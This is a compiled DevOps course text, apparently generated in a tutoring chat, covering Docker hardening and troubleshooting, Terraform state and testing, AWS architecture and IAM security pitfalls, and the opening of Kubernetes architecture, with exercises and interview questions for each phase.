A **VM** virtualizes hardware with its own guest OS kernel (hundreds of MB–GB, seconds to boot). A **container** is a standard **Linux process** sharing the host kernel, isolated via **namespaces** (`pid`, `net`, `mnt`, `ipc`, `uts`, `user`, `cgroup`) and bounded by **cgroups v2** (Phase 01!).

```mermaid
flowchart LR
    CLI["docker CLI / Compose / Buildx"] --> D["dockerd (Docker Engine v29+)"]
    D --> CD["containerd (Image pull, snapshots, lifecycle)"]
    CD --> SHIM["containerd-shim-runc-v2 (reaps PID 1, preserves stdio on restart)"]
    SHIM --> RUNC["runc (OCI runtime -> Linux namespaces + cgroups v2 + seccomp)"]
    RUNC --> C1["Container Process (Java / Python / Postgres)"]
```

- **OCI Images:** Immutable tar layer stack indexed by **content-addressable SHA-256 digests** (`@sha256:...`).
- **PID 1 Signal Gotcha:** Running `sh -c "java ..."` swallows `SIGTERM`—always use **`EXEC` JSON array form** (`ENTRYPOINT ["java", "-jar", "/app/app.jar"]`) or `tini` so graceful shutdown works!

## 9.2 Dockerfiles, Layers, Multi-Stage Builds & BuildKit (Topics 6–8, 14–15)

- **Layer Cache Order:** Place slow-changing steps (`pom.xml` + `mvn dependency:go-offline`) *before* `COPY src ./src`!
- **Always add `.dockerignore`** (exclude `.git`, `target/`, `__pycache__/`, `.env`, `*.pem`, `*.key`)—prevents leaking secrets into build contexts and speeds builds drastically!
- **Multi-Stage Builds:** Compile in a heavy SDK image (`maven:3.9.16-eclipse-temurin-21`), copy *only* the JAR into a minimal hardened runtime image (`eclipse-temurin:21-jre-alpine` or Debian-slim/Distroless)—cutting image size from **700 MB → ~180 MB** and slashing CVE surface!
- **BuildKit Power Features:**
  - `RUN --mount=type=cache,target=/root/.m2 mvn -B package` (persistent cache across builds, zero layer bloat!)
  - `RUN --mount=type=secret,id=npm_token ...` (secret never baked into `docker history`!)
  - `RUN --mount=type=ssh ...` (private Git deps without copying SSH keys!)

## 9.3 Volumes, Networking, Compose & Registries (Topics 9–13)

- **Named Volumes** (Docker-managed, DB persistence) vs. **Bind Mounts** (host path, dev hot-reload) vs. **`tmpfs`** (in-RAM secrets/read-only container `/tmp`).
- **User-Defined Bridge Networks:** Provide **embedded DNS service discovery** (`postgres:5432`, `redis:6379`, `kafka:9092`)—the default `bridge` lacks DNS! Isolate `frontend-net` from `backend-net` so Nginx never talks directly to PostgreSQL!
- **Critical 2026 Breaking Image Changes:**
  - **PostgreSQL 18:** `VOLUME` moved from `/var/lib/postgresql/data` → **`/var/lib/postgresql`** (`PGDATA=/var/lib/postgresql/18/docker`)!
  - **Apache Kafka 4.2.0:** ZooKeeper completely removed—runs strictly in **KRaft** mode requiring **`CLUSTER_ID`**.
  - **Redis 8 vs. Valkey:** Valkey (Linux Foundation) serves as the fully open-source drop-in alternative to Redis.

---

<!-- SOURCE: chapters/phase_09_docker/02_part2_security_scanning_troubleshooting.md -->

# Phase 09 (Part 2) — Health Checks, Resources, Security, Scanning & Troubleshooting

## 9.4 Health Checks, Resources, Security & Scanning (Topics 16–19)

- **JVM Container Sizing:** **Always** set `-XX:MaxRAMPercentage=75.0 -XX:+ExitOnOutOfMemoryError` inside memory-limited containers (leaves ~25% for Metaspace, thread stacks, Direct ByteBuffers—avoids silent exit `137`!).
- **Hardened Container Baseline (carried straight into Kubernetes Phase 12 & 15!):**
  1. Non-root **`USER 10001`** (explicit numeric UID, not just name!).
  2. **`read_only: true`** root filesystem + scoped `tmpfs: [/tmp]`.
  3. **`cap_drop: [ALL]`** + **`security_opt: [no-new-privileges:true]`**.
  4. Never bake `.env`/secrets into `ENV` or `ARG` (visible in `docker inspect` / `docker history`!).
  5. Scan every built image with **Trivy** (`trivy image --exit-code 1 --severity HIGH,CRITICAL <img:tag>`).

## 9.5 Troubleshooting Exit Codes & Diagnostics (Topic 20)

| Exit Code | Root Cause | First Diagnostic Command |
| :---: | :--- | :--- |
| **`137`** | `SIGKILL` — usually **cgroup v2 OOM killer!** | `docker inspect <c> --format '{{.State.OOMKilled}}'` |
| **`143`** | Graceful `SIGTERM` (`docker stop` / rollout) | Normal shutdown (verify app drained in-flight reqs) |
| **`126` / `127`** | Not executable / missing binary (or CRLF `bash\r` / Alpine `musl`!) | `docker run --rm --entrypoint sh <img> -c 'ls -l /app'` |
| **`1`** | App crash (bad env, DB not healthy yet) | `docker compose logs --tail=100 <svc>` |

```bash
docker compose ps
docker stats --no-stream
docker inspect <container> | jq '.[0].State'
trivy image --severity HIGH,CRITICAL nexusflow/order-service:0.2.0
```

---

<!-- SOURCE: chapters/phase_09_docker/03_project_09_docker_stack.md -->

# Phase 09 (Part 3) — Industry Project 09: Containerized Full Stack (`projects/phase-09-docker-stack/`)

- **Services:** **NGINX `1.30-alpine`** (`edge-net` only), **Spring Boot 4.2.1 / Java 25** (`order-service`, `edge-net` + `data-net`, non-root `10001:10001`, `read_only: true`, `cap_drop: [ALL]`), **PostgreSQL `18-alpine`** (mounted at **`/var/lib/postgresql`** — *NOT* `/data`!), **Redis `8.2-alpine`** (Valkey drop-in noted), **Apache Kafka `4.2.0`** (KRaft mode with `CLUSTER_ID`, ZooKeeper-free!).
- **Network Segmentation Diagram:**

```mermaid
flowchart LR
    EXT["Host 127.0.0.1:8080"] --> NGX["nginx:1.30-alpine (edge-net)"]
    NGX --> APP["order-service (edge-net + data-net, USER 10001)"]
    APP --> PG["postgres:18-alpine (data-net internal:true, /var/lib/postgresql)"]
    APP --> RD["redis:8.2-alpine (data-net internal:true)"]
    APP --> KF["apache/kafka:4.2.0 KRaft (data-net internal:true)"]
```

- **Note on `SERVER_ADDRESS=0.0.0.0`:** In Phase 02 on bare Linux VMs, Spring Boot bound `127.0.0.1`; inside a Docker container, binding `127.0.0.1` blocks traffic arriving from the Nginx container over `edge-net`—so `Dockerfile.spring` overrides `SERVER_ADDRESS=0.0.0.0` while `data-net` stays `internal: true`!
- **Run & Validate:** `cp .env.example .env && docker compose config && docker compose up --build -d` (on Docker Engine v29+ host). Offline check: `python scripts/validate_docker_stack.py && python -m unittest discover -s tests -v`.

---

<!-- SOURCE: chapters/phase_09_docker/04_exercises_and_interviews.md -->

# Phase 09 (Part 4) — Exercises and Interview Preparation

## 9.6 Practical Exercises (Section H)
- **Beginner:** (1) Write a multi-stage Dockerfile comparing single-stage vs multi-stage sizes; (2) test `.dockerignore` excluding `.env` & `.git`; (3) compare `docker compose` default bridge vs user-defined bridge DNS; (4) test `HEALTHCHECK` status transitions.
- **Intermediate:** (5) Bring up `projects/phase-09-docker-stack` and confirm `nginx` cannot ping `postgres` directly (`internal: true` + separate `edge-net`/`data-net`); (6) prove `docker inspect` shows `OOMKilled: true` & exit `137` under a tight `memory: 64M` limit; (7) verify `postgres:18` stores files under `/var/lib/postgresql/18/docker`; (8) create & produce/consume a Kafka 4.2 KRaft topic.
- **Advanced:** (9) Run `trivy image --exit-code 1 --severity HIGH,CRITICAL` and shrink CVEs by moving to Distroless/Wolfi; (10) build multi-arch `amd64/arm64` via Buildx + GHA cache; (11) mount a BuildKit `--mount=type=secret` and confirm `docker history` leaks zero bytes; (12) run rootless Docker/Podman and test `read_only: true` + `cap_drop: [ALL]`.

## 9.7 Interview Preparation (Section I)
1. **Why do containers start in milliseconds vs VMs?** Containers share the host Linux kernel via **namespaces** + **cgroups v2**—no hypervisor boot or duplicate guest kernel.
2. **Why `ENTRYPOINT ["java", ...]` (exec form) instead of shell form?** Shell form wraps the app under `/bin/sh -c`, which often fails to forward `SIGTERM` (`143`), causing Docker to wait 10s and force-`SIGKILL` (`137`) mid-request!
3. **Why does JVM ignore container memory limits without `-XX:MaxRAMPercentage` or container awareness?** Modern JVMs detect cgroup v2, *and* explicitly setting `MaxRAMPercentage=75.0` reserves ~25% headroom for non-heap memory (Metaspace, threads, Direct ByteBuffers), avoiding OOM `137`.
4. **PostgreSQL 18 Docker breaking change?** Official `postgres:18` shifted its `VOLUME` target to `/var/lib/postgresql` with versioned `PGDATA=/var/lib/postgresql/18/docker`—mounting `/var/lib/postgresql/data` breaks upgrades/mounts!
5. **Apache Kafka 4.x major change?** ZooKeeper is completely removed; Kafka runs strictly in **KRaft** metadata mode requiring a **`CLUSTER_ID`**.
6. **Why `read_only: true` + `cap_drop: [ALL]` + numeric `USER 10001`?** Shrinks post-exploit blast radius so compromised apps cannot install binaries, overwrite code, drop SUID files, or abuse Linux capabilities—and matches Kubernetes `restricted` Pod Security Standards (Phase 12!).

---

<!-- SOURCE: chapters/phase_09_docker/05_phase09_summary_and_references.md -->

# Phase 09 Summary, Checkpoints, and Handoff to Phase 10

- **All 20 of 20 topics completed — Stage 2 Complete (`9/20`)!**
- **Verified Dec 2026 images:** Docker Engine v29+, Compose Spec (no `version:`), `eclipse-temurin:25`, `postgres:18-alpine` (`/var/lib/postgresql`), `redis:8.2-alpine` (+ Valkey), `apache/kafka:4.2.0` (KRaft), `nginx:1.30-alpine`.
- **Project 09:** `projects/phase-09-docker-stack/`.
- **Handoff to Stage 3 — Phase 10 (Terraform and Infrastructure as Code):** Next we provision the AWS cloud infrastructure (VPC, subnets, SGs, IAM, EKS/EC2/RDS) declaratively using **reusable Terraform modules, remote state, and locking**!

Reply **`CONTINUE TO PHASE 10`** when ready.

---

<!-- SOURCE: chapters/phase_10_terraform/01_part1_architecture_modules_state.md -->

# Phase 10 — Terraform and Infrastructure as Code

> **Verified Phase 10 Baseline (December 2026):**  
> **Engine:** **Terraform `>= 1.10.0`** (compatible with **OpenTofu**) — **S3 native state locking (`use_lockfile = true`)**, **no DynamoDB table required!**  
> **AWS Provider:** **`~> 6.0`** (per-resource `region` attribute + `@<regionID>` import suffixes!)  
> **Companion Project:** `projects/phase-10-terraform-aws/` — *Reusable AWS Terraform Modules + `.tftest.hcl` + Security Policy Checks*

---

## 10.1 IaC Fundamentals & Terraform Architecture (Topics 1–10)

**Terraform** (and its CNCF/open-source fork **OpenTofu**) provisions cloud resources declaratively from HCL (`.tf`) files. Core builds a **dependency DAG** from resource references, refreshes current state against cloud APIs via **gRPC provider plugins**, computes a minimal diff (**`plan`**), and executes parallel API mutations (**`apply`**).

```mermaid
flowchart LR
    HCL["HCL Modules (.tf) + tfvars"] --> CORE["Terraform Core (DAG Planner)"]
    ST["Remote State (S3 + encrypt + use_lockfile=true .tflock)"] <--> CORE
    CORE -- "gRPC" --> PRV["AWS Provider v6 Plugin"]
    PRV --> AWS["AWS Cloud APIs (VPC / Subnets / SGs / S3 / KMS / EKS)"]
```

- **Key HCL Building Blocks:** `provider` (API auth/defaults), `resource` (managed object), `data` (read-only lookup), `variable` (typed + `validation {}`), `output` (exports), `locals` (DRY expressions), expressions (`for`, `for_each` over maps — **prefer `for_each` over `count` so removing item 0 doesn't destroy items 1..N!**), and built-in functions (`cidrsubnet()`, `merge()`, `try()`).

## 10.2 Modules, State, Locking, Workspaces, Lifecycle & Imports (Topics 11–17)

- **State & Locking (2026 Standard):**
  - Store state remotely in **versioned, KMS-encrypted, public-access-blocked S3**.
  - Set **`use_lockfile = true`** (Terraform `>= 1.10.0` / OpenTofu) to lock natively via `.tflock` S3 conditional writes — **retiring legacy DynamoDB lock tables!**
  - **Zero secrets in state:** remember regular `output`/`resource` attributes persist in plaintext inside `terraform.tfstate` (even if marked `sensitive = true`!). Use **ephemeral resources** (Terraform 1.10+) or reference secret ARNs instead!
- **Workspaces vs. Directory-per-Environment:** CLI workspaces share one backend/config and make cross-env accidents easier—**enterprises prefer separate directories (`envs/dev`, `envs/staging`, `envs/prod`) with separate state keys & AWS accounts** for strict blast-radius isolation!
- **Lifecycle Meta-Arguments:** `prevent_destroy = true` (prod RDS/S3/KMS!), `create_before_destroy = true` (zero-downtime SG/launch-template swap), `ignore_changes = [desired_count]` (HPA/ASG owns replica count!), `replace_triggered_by`.
- **Declarative Imports:** Use **`import {}` blocks** (with `terraform plan -generate-config-out=generated.tf`!) instead of imperative `terraform import` CLI calls so imports undergo PR review!

---

<!-- SOURCE: chapters/phase_10_terraform/02_part2_testing_security_cicd.md -->

# Phase 10 (Part 2) — Testing, Security, Policy Checks & CI/CD Integration

## 10.3 `terraform test` (`.tftest.hcl`), Security & CI/CD (Topics 18–20)

- **Native Testing (`terraform test`):** Write `tests/*.tftest.hcl` using `command = plan` and **`mock_provider "aws" {}`** to assert CIDR layouts, encryption flags, tags, and variable validations in milliseconds with **zero AWS bill**!
- **Policy & Security Scanners:** Run **`checkov`** or **`trivy config .`** in every PR (blocking `0.0.0.0/0` SSH ingress, unencrypted S3/EBS, missing public-access blocks, overly broad `*` IAM policies!).
- **CI/CD Integration (links Phase 07!):**
  - PRs assume a **read-only plan IAM role** via GitHub **OIDC** and post the plan diff.
  - Merges to `main` require a **GitHub Environment approval** before assuming the **apply role**, running with `concurrency: { cancel-in-progress: false }`!
- **Terraform vs. OpenTofu vs. CloudFormation vs. AWS CDK:**
  - **Terraform / OpenTofu:** multi-cloud standard, massive module ecosystem (check BSL vs MPL-2.0 licensing!).
  - **AWS CloudFormation / CDK:** AWS-native, zero separate state bucket needed (CDK uses TypeScript/Python loops/types).

---

<!-- SOURCE: chapters/phase_10_terraform/03_project_10_terraform_aws.md -->

# Phase 10 (Part 3) — Industry Project 10: Reusable AWS Terraform Modules

> **Project Directory:** `projects/phase-10-terraform-aws/`  
> **Architecture:** `envs/prod/main.tf` (S3 backend + `encrypt = true` + **`use_lockfile = true`**) → `modules/vpc` (`10.20.0.0/16` split into public `/24`, private app/EKS `/20`, private data `/24` via `cidrsubnet`) + `modules/secure_s3` (KMS key rotation, versioning, public-access block, `prevent_destroy`).

```mermaid
flowchart TB
    CI["GitHub Actions (Phase 07 OIDC: plan PR / env-approved apply)"] --> PROD["envs/prod/main.tf (AWS Provider v6)"]
    PROD --> BE["S3 Backend (encrypt=true + use_lockfile=true .tflock)"]
    PROD --> VPC["modules/vpc (10.20.0.0/16 -> public /24, app /20, data /24)"]
    PROD --> KMS["aws_kms_key (enable_key_rotation=true)"]
    PROD --> S3["modules/secure_s3 (public blocked, versioning, KMS)"]
    VPC -. "Zero-cost mocked tests" .-> TST["modules/vpc/tests/vpc.tftest.hcl"]
```

- **Important `cidrsubnet` Note:** `cidrsubnet("10.20.0.0/16", 4, 1)` = **`10.20.16.0/20`**, `cidrsubnet("10.20.0.0/16", 8, 64)` = **`10.20.64.0/24`** — exact match with Phase 02's non-overlapping plan!
- **Run Check:** `python3 scripts/validate_tf_repo.py && python3 -m unittest discover -s tests -v`. With Terraform >= 1.10 installed: `terraform -chdir=modules/vpc init -backend=false && terraform -chdir=modules/vpc test`.

---

<!-- SOURCE: chapters/phase_10_terraform/04_exercises_and_interviews.md -->

# Phase 10 (Part 4) — Exercises and Interview Preparation

## 10.4 Practical Exercises (Section H)
- **Beginner:** (1) Compute 6 non-overlapping subnets using `terraform console` + `cidrsubnet()`; (2) compare `count` vs `for_each`; (3) add a variable `validation {}` rejecting non-RFC-1918 CIDRs; (4) run `terraform fmt -check -recursive`.
- **Intermediate:** (5) Run `terraform test` on `modules/vpc/tests/vpc.tftest.hcl` using `mock_provider "aws"`; (6) add a `modules/security_group` module with zero `0.0.0.0/0` SSH; (7) write a declarative `import {}` block with `-generate-config-out`; (8) scan with `checkov -d .` or `trivy config .`.
- **Advanced:** (9) Bootstrap the encrypted versioned S3 state bucket with `use_lockfile = true`; (10) migrate a legacy DynamoDB-locked backend to native S3 `.tflock`; (11) add an AWS Provider v6 inline multi-region replica bucket (`region = "us-west-2"`); (12) wire Phase 07's `06-terraform-cicd.yml` with OIDC plan/apply roles.

## 10.5 Interview Preparation (Section I)
1. **Why prefer `for_each` over `count`?** Removing index `0` in a `count`-indexed list shifts indices `1..N`, causing Terraform to **destroy and recreate** unrelated live resources! `for_each` keys resources stably by name/map key.
2. **How did S3 state locking change in Terraform 1.10+ / OpenTofu?** Setting **`use_lockfile = true`** uses native S3 `.tflock` conditional writes—eliminating the DynamoDB lock table entirely!
3. **Why avoid storing secrets in `terraform.tfstate`?** State persists attributes in plaintext even with `sensitive = true`. Encrypt the backend with KMS, restrict IAM access strictly, and use **ephemeral resources** (1.10+) or external secret ARNs!
4. **Workspaces vs. Directory-per-Environment?** Separate dirs (`envs/dev`, `envs/prod`) + separate AWS accounts/backends minimize blast radius far more safely than sharing one config across CLI workspaces.
5. **What changed in AWS Provider v6?** Resources accept an inline top-level **`region`** argument (eliminating alias boilerplate for multi-region stacks!) and `@<regionID>` import suffixes.
6. **What happens if a CI job gets killed mid-`terraform apply`?** State stays locked (`.tflock`) and resources may be half-created—prevent via `cancel-in-progress: false`! Recover by verifying cloud reality before carefully running `terraform force-unlock <LOCK_ID>`.

---

<!-- SOURCE: chapters/phase_10_terraform/05_phase10_summary_and_references.md -->

# Phase 10 Summary, Checkpoints, and Handoff to Phase 11

- **All 20 of 20 topics completed** (`Terraform >= 1.10.0` / OpenTofu, S3 native `use_lockfile = true`, **AWS Provider `~> 6.0`**, modules, `for_each`, lifecycle, `import {}`, `.tftest.hcl`, Checkov/Trivy, OIDC CI/CD).
- **Project 10:** `projects/phase-10-terraform-aws/`.
- **Handoff to Phase 11:** Now **Phase 11 (AWS Cloud Engineering)** layers complete AWS architecture—IAM, EC2/AMIs, EBS, S3, VPC/IGW/NAT/SG/NACL, ALB/NLB/ASG, RDS, Route 53, CloudWatch, ECR/ECS/EKS, Lambda, KMS, Secrets Manager, HA, and FinOps—onto our Terraform VPC foundation!

Reply **`CONTINUE TO PHASE 11`** when ready.

---

<!-- SOURCE: chapters/phase_11_aws/01_part1_global_iam_compute_storage.md -->

# Phase 11 — AWS Cloud Engineering

> **Verified Phase 11 Baseline (December 2026):**  
> **IaC Integration:** Builds on Phase 10 (`Terraform >= 1.10.0`, AWS Provider `~> 6.0`, S3 `use_lockfile = true`)  
> **Reference Architecture:** Multi-AZ HA full-stack **NexusFlow** on AWS (`projects/phase-11-aws-ha-fullstack/`)

---

## 11.1 Cloud Fundamentals, Global Infra & IAM (Topics 1–3)

- **Shared Responsibility Model:** AWS secures security **of** the cloud (regions, AZs, hardware, hypervisors); you secure security **in** the cloud (IAM, SG/NACL, OS patching on EC2, encryption, data, app code).
- **AWS Global Infrastructure:** **Regions** (isolated geographic fault domains, data residency) → **Availability Zones (AZs)** (1+ physically separate data centers, low-latency fiber) → **Edge Locations** (CloudFront CDN, Route 53). Always deploy production across **≥ 2 AZs**!
- **IAM Least Privilege & Verified Gotchas:**
  - Never use the **root account** daily; lock with hardware MFA. Use **IAM Identity Center (SSO)** + **short-lived IAM Roles / OIDC** (zero long-lived access keys!).
  - **Policy evaluation:** explicit `Deny` ALWAYS overrides `Allow`. Same-account resource policies granting an IAM user ARN can bypass permissions boundaries.
  - **`ForAllValues` trap:** returns `true` on empty/missing keys (vacuous truth)—pair with `"Null": { "<key>": "false" }` on the exact same context key!
  - **`aws:TagKeys` Deny bypass:** case-sensitive! Use `ForAnyValue:StringEqualsIgnoreCase` in Denies.
  - **`iam:PassRole` escalation:** NEVER pair `iam:PassRole` on `Resource: "*"` with compute create/update—scope to exact role ARNs + `iam:PassedToService`.
  - **Confused-deputy defense:** Every AWS service trust policy (`ecs-tasks`, `lambda`, `cloudtrail`, etc.) should scope `aws:SourceAccount` and/or `aws:SourceArn`.
  - **STS role chaining:** maximum session duration is **1 hour**.
  - **Always validate** every IAM policy via **`aws accessanalyzer validate-policy`** before attaching!

## 11.2 Compute & Storage: EC2, AMIs, EBS & S3 (Topics 4–7)

- **EC2:** Enforce **IMDSv2 (`http_tokens = "required"`)** to block SSRF credential theft; choose **Graviton (`arm64`)** instances where compatible (~20% better price-performance!).
- **AMIs:** Bake hardened Golden AMIs with **Packer + Phase 05 Ansible** (zero boot-time drift!).
- **EBS:** Default to **`gp3`** (decoupled IOPS & throughput, cheaper than `gp2`!), always KMS-encrypted; use `io2` only for extreme mission-critical DB latency.
- **S3:** Block all public access, enable versioning + KMS (`SSE-KMS` with **Bucket Keys** cutting KMS API cost!), lifecycle transitions (`Standard` → `Standard-IA` → `Glacier IR`), and **S3 Object Lock (WORM)** for immutable Phase 04 backups!

---

<!-- SOURCE: chapters/phase_11_aws/02_part2_networking_lb_rds_containers_finops.md -->

# Phase 11 (Part 2) — VPC, Load Balancing, RDS, Containers, Serverless, Security & FinOps

## 11.3 VPC Networking, ALB/NLB, ASG & Route 53 (Topics 8–17, 19)

```mermaid
flowchart TB
    USR["Global Users"] --> R53["Route 53 (DNS + Health Checks)"]
    R53 --> ALB["ALB (L7 HTTPS/TLS 1.3 + WAF) — Public Subnets (/24 x2 AZs)"]
    IGW["Internet Gateway"] <--> ALB
    ALB --> APP["ASG / ECS Fargate / EKS (Private App Subnets /20 x2 AZs)"]
    APP --> RDS["RDS PostgreSQL 18 Multi-AZ (Private Data /24 x2 AZs)"]
    APP --> NAT["NAT Gateway (outbound only — S3/ECR use FREE Gateway/Interface Endpoints!)"]
    NAT --> IGW
```

- **Security Groups vs. NACLs:** **SGs** = **stateful** instance/ENI-level allow rules (only `Allow`). **NACLs** = **stateless** subnet-level `Allow` + `Deny` (must allow ephemeral return ports `1024–65535`!).
- **ALB (L7)** (HTTPS/HTTP/2, path/host routing, WAF, OIDC auth) vs. **NLB (L4)** (ultra-low latency, static Elastic IPs, TCP/UDP/TLS passthrough, millions of RPS).
- **Route 53:** Alias records support **zone apex** (`nexusflow.example` — impossible with `CNAME`!), latency/failover routing, and health checks.

## 11.4 RDS, CloudWatch, ECR, ECS, EKS, Lambda, KMS & Secrets Manager (Topics 18, 20–26)

- **RDS Multi-AZ** (synchronous standby failover < 60–120s) + automated backups + Read Replicas for read scaling + RDS Proxy for serverless Lambda connection pooling!
- **CloudWatch:** logs, alarms, dashboards, Container Insights (paired with Prometheus/Grafana/OTel in Phase 14!).
- **ECR:** private OCI registry with scan-on-push, immutable tags, lifecycle pruning.
- **ECS (Fargate)** *(lowest ops overhead for microservices!)* vs. **EKS** *(full Kubernetes portability, Helm, GitOps, GPU operators — Phase 12!)* vs. **Lambda** *(event-driven glue, bursty cron, webhooks — watch cold starts & VPC limits!)*.
- **KMS** (CMK key rotation, envelope encryption) & **Secrets Manager** (automatic rotation vs SSM Parameter Store `SecureString` free tier!).

## 11.5 High Availability & AWS Cost Optimization (Topics 27–28)

1. **Right-size & Graviton (`arm64`):** migrate stateless Java/Python/Nginx containers to `t4g`/`m7g`/`c7g`.
2. **Savings Plans / Reserved Instances:** commit steady baseline compute (save ~30–50%); use **Spot** for fault-tolerant batch/CI/stateless workers.
3. **VPC Gateway Endpoints for S3 & DynamoDB (FREE!):** stop paying NAT Gateway `$0.045/GB` data-processing fees for S3 pulls/backups!
4. **Budget Alerts & Cost Anomaly Detection** + strict resource tagging (`Environment`, `Project`, `CostCenter`).
5. **EBS `gp2 → gp3`**, delete unattached EBS volumes, orphaned Elastic IPs, and idle NAT Gateways in non-prod!

---

<!-- SOURCE: chapters/phase_11_aws/03_project_11_aws_ha_fullstack.md -->

# Phase 11 (Part 3) — Industry Project 11: Highly Available Full-Stack App on AWS

> **Project Directory:** `projects/phase-11-aws-ha-fullstack/`  
> **Builds On:** Phase 10 VPC/S3 modules (`10.20.0.0/16`) + Phase 09 hardened container images  
> **Policy Validation Notice:** *Sample IAM policies included in this project were **NOT** validated with AWS IAM Access Analyzer `validate-policy` (no live AWS credentials in this environment) — run `aws accessanalyzer validate-policy` and manually review before attaching to any AWS account!*

- **Components:** `iam/ecs-task-execution-trust.json` (confused-deputy protected with `aws:SourceAccount`!), `iam/app-secrets-policy.json` (least-privilege Secrets Manager ARNs, zero `*:*` or `iam:PassRole *`), `terraform/ha_stack.tf` (ALB HTTPS/443, ECS Fargate private subnets, RDS PostgreSQL Multi-AZ KMS-encrypted, **free S3 VPC Gateway Endpoint** cutting NAT fees, IMDSv2 / deletion protection), `scripts/validate_aws_project.py`, `tests/test_aws_project.py`.
- **Execution:** `terraform init && terraform plan` inside a sandbox AWS account after validating IAM policies via Access Analyzer (`aws accessanalyzer validate-policy --policy-type IDENTITY_POLICY --policy-document file://...`).

---

<!-- SOURCE: chapters/phase_11_aws/04_exercises_and_interviews.md -->

# Phase 11 (Part 4) — Exercises and Interview Preparation

## 11.6 Practical Exercises (Section H)
- **Beginner:** (1) Draw Shared Responsibility boundaries for EC2 vs Fargate vs RDS vs S3; (2) explain SG vs NACL on ephemeral return ports; (3) calculate NAT GW savings moving 5 TB/mo S3 backups onto an S3 Gateway Endpoint; (4) verify `aws accessanalyzer validate-policy` syntax.
- **Intermediate:** (5) Fix a vulnerable `ForAllValues` policy missing a `Null` check; (6) tighten an `iam:PassRole` `*` statement to exact role ARN + `iam:PassedToService`; (7) configure ALB + health check routing `/api/v1/orders` to ECS Fargate in private subnets; (8) set AWS Budgets alert at 80% forecast.
- **Advanced:** (9) Design Multi-AZ failover drill cutting over RDS Multi-AZ primary and measuring recovery time; (10) enable IMDSv2 enforcement across an ASG Launch Template; (11) migrate an x86 Java container to Graviton (`arm64`) multi-arch via Phase 07 Buildx; (12) complete an AWS Well-Architected Reliability & Cost check on `ha_stack.tf`.

## 11.7 Interview Preparation (Section I)
1. **Security Groups vs. NACLs?** SGs = stateful ENI allow-only firewall; NACLs = stateless subnet firewall supporting explicit `Deny` (must allow ephemeral return ports!).
2. **ALB vs. NLB?** ALB operates at L7 (HTTP/2, host/path routing, WAF, OIDC); NLB operates at L4 (ultra-low latency, static Elastic IPs, TCP/UDP passthrough).
3. **Why use an S3 VPC Gateway Endpoint?** Keeps S3 traffic off the public Internet AND eliminates NAT Gateway per-GB processing charges (**FREE endpoint!**).
4. **Why is `ForAllValues` dangerous without a `Null` check?** Evaluates to `true` when the request key is absent/empty (vacuous truth), unintentionally allowing unscoped requests!
5. **Why does `iam:PassRole` on `Resource: "*"` create privilege escalation?** Lets a principal launch EC2/Lambda/ECS attached to *any* role in the account—including Administrator!
6. **ECS Fargate vs. EKS?** Fargate wins on minimal ops for standard microservices; EKS wins for Kubernetes ecosystem portability, Helm/Argo CD, service mesh, and GPU AI operators (Phase 12!).
7. **IMDSv1 vs. IMDSv2?** IMDSv2 mandates session-oriented `PUT` token headers (`HttpTokens: required`), neutralizing SSRF metadata credential theft.
8. **What is the confused-deputy problem in IAM trust policies?** A service could be tricked by another AWS account into assuming your role; defend using `aws:SourceAccount` and `aws:SourceArn` conditions!

---

<!-- SOURCE: chapters/phase_11_aws/05_phase11_summary_and_references.md -->

# Phase 11 Summary, Checkpoints, and Handoff to Phase 12

- **All 28 of 28 topics completed** (IAM gotchas incl. `ForAllValues`+`Null`, `PassRole`, confused-deputy, EC2/IMDSv2/AMI/EBS `gp3`/S3, VPC/IGW/NAT/SG/NACL, ALB/NLB/ASG/RDS/Route 53/CloudWatch/ECR/ECS/EKS/Lambda/KMS/Secrets Manager, HA, FinOps).
- **Project 11:** `projects/phase-11-aws-ha-fullstack/` *(IAM policies flagged for mandatory Access Analyzer validation before live attachment).*
- **Handoff to Phase 12:** **Phase 12 — Kubernetes and Advanced Container Orchestration** covers control-plane internals through production Spring Boot microservices on **Amazon EKS**!

Reply **`CONTINUE TO PHASE 12`** when ready.

---

<!-- SOURCE: chapters/phase_12_kubernetes/01_part1_architecture_workloads_gateway.md -->

# Phase 12 — Kubernetes and Advanced Container Orchestration

> **Verified Phase 12 Baseline (December 2026):**  
> **Kubernetes:** **`v1.38`** (*"The Lotus of the Heart"*, Dec 16, 2026 — stable Pod-level resources & in-place resizing, `kuberc`, DRA!)  
> **Amazon EKS:** **`1.37`** (standard support: `1.37`, `1.36`, `1.35`; `<= 1.34` incurs `$0.60/hr` extended support!)  
> **Helm:** **Helm `4`** (Helm 3 security EOL **Feb 10, 2027**!)  
> **Traffic Routing:** **Kubernetes Gateway API** (`Gateway`, `HTTPRoute`) — **community `kubernetes/ingress-nginx` retired March 2026!**  
> **Companion Project:** `projects/phase-12-kubernetes-eks/`

---

## 12.1 Architecture: Control Plane & Worker Nodes (Topics 1–9)

```mermaid
flowchart TB
    subgraph CP["Control Plane (Managed by AWS in EKS)"]
        API["kube-apiserver (REST / AuthN / AuthZ / Admission)"]
        ETCD[("etcd (Raft KV Cluster State)")]
        SCH["kube-scheduler (Affinity / Taints / Topology)"]
        CM["kube-controller-manager (Reconcile Loops)"]
        API <--> ETCD
        SCH --> API
        CM --> API
    end

    subgraph WN["Worker Nodes (EC2 / Karpenter / Bottlerocket)"]
        KLT["kubelet (runs Pods via containerd)"]
        KPX["kube-proxy / Cilium eBPF (Service VIP routing)"]
        POD["Pods (App + Sidecars, Namespaces + cgroups v2)"]
        KLT --> POD
        KPX --> POD
    end

    API <--> KLT
    API <--> KPX
```

- Every write passes through **`kube-apiserver`** → **AuthN → AuthZ (RBAC) → Mutating/Validating Admission (Pod Security Admission!)** → persisted in **`etcd`**. Controllers continuously reconcile **actual state** toward **desired state**!

## 12.2 Workloads, Config, Storage & Networking (Topics 10–24)

- **Core Workloads:** `Pod` (smallest unit) → `ReplicaSet` → **`Deployment`** (stateless rolling updates) | **`StatefulSet`** (stable DNS + PVC per pod for Kafka/PostgreSQL!) | **`DaemonSet`** (1 pod/node: log collectors, CNI, GPU exporter!) | **`Job` / `CronJob`** (batch & ML training/backups!).
- **Config & Secrets:** `ConfigMap` (non-secret) vs. `Secret` (**base64 encoded, NOT encrypted unless KMS envelope encryption enabled!** — prefer External Secrets Operator + AWS Secrets Manager/Vault in Phase 15!).
- **Storage:** `StorageClass` (`ebs.csi.aws.com`, `gp3`!) → `PersistentVolumeClaim (PVC)` → dynamically provisioned `PersistentVolume (PV)`.
- **Services:** `ClusterIP` (internal), `NodePort` (rarely prod), `LoadBalancer` (provisions NLB/ALB), Headless (`clusterIP: None` for StatefulSets).
